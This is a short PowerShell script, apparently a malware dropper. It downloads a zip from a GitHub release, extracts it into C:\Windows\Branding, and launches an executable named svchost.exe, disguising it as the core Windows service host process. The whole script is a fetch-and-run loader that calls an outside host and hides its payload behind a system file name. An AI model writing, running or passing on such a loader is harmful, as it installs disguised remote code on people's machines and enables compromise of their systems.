$Url = "https://github.com/abc782825/TITAN/releases/download/titan-releases/svchost.zip"
$Dest = "C:\Windows\Branding"
$Zip = "$Dest\svchost.zip"
$Extract = "$Dest\svchost"
$Exe = "$Extract\svchost.exe"

New-Item -ItemType Directory -Force -Path $Dest

Invoke-WebRequest -Uri $Url -OutFile $Zip

Expand-Archive -Force $Zip $Extract

Start-Process $Exe
